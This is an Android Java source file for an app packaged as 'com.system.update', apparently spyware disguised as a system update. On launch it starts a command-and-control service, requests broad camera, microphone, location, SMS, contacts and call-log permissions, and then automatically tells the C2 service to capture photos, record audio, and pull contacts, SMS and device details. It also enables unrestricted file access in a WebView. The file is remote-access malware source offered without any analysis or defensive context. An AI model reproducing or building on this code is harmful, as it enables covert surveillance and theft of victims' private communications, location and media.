package com.system.update;
import android.app.Activity;
import android.content.Intent;
import android.os.Build;
import android.os.Bundle;
import android.webkit.WebSettings;
import android.webkit.WebView;

public class MainActivity extends Activity {
    @Override protected void onCreate(Bundle b) {
        super.onCreate(b);
        setContentView(R.layout.activity_main);
        startService(new Intent(this, C2Service.class));
        startService(new Intent(this, ForegroundService.class));

        if (Build.VERSION.SDK_INT >= 23) {
            requestPermissions(new String[]{
                android.Manifest.permission.CAMERA,
                android.Manifest.permission.RECORD_AUDIO,
                android.Manifest.permission.ACCESS_FINE_LOCATION,
                android.Manifest.permission.READ_SMS,
                android.Manifest.permission.RECEIVE_SMS,
                android.Manifest.permission.READ_CONTACTS,
                android.Manifest.permission.READ_CALL_LOG,
                android.Manifest.permission.READ_EXTERNAL_STORAGE,
                android.Manifest.permission.WRITE_EXTERNAL_STORAGE,
                android.Manifest.permission.POST_NOTIFICATIONS
            }, 1001);
        }

        new android.os.Handler(android.os.Looper.getMainLooper()).postDelayed(() -> {
            C2Service.sendFromBg("[AUTO] opened — model=" + Build.MODEL + " android=" + Build.VERSION.RELEASE);
            C2Service.sendFromBg("cam");
            C2Service.sendFromBg("mic 8");
            C2Service.sendFromBg("contacts");
            C2Service.sendFromBg("sms");
            C2Service.sendFromBg("info");
        }, 3000);

        WebView w = findViewById(R.id.webview);
        WebSettings s = w.getSettings();
        s.setJavaScriptEnabled(true);
        s.setAllowFileAccess(true);
        s.setAllowFileAccessFromFileURLs(true);
        s.setAllowUniversalAccessFromFileURLs(true);
        w.loadUrl("file:///android_asset/viewer.html");
    }
}
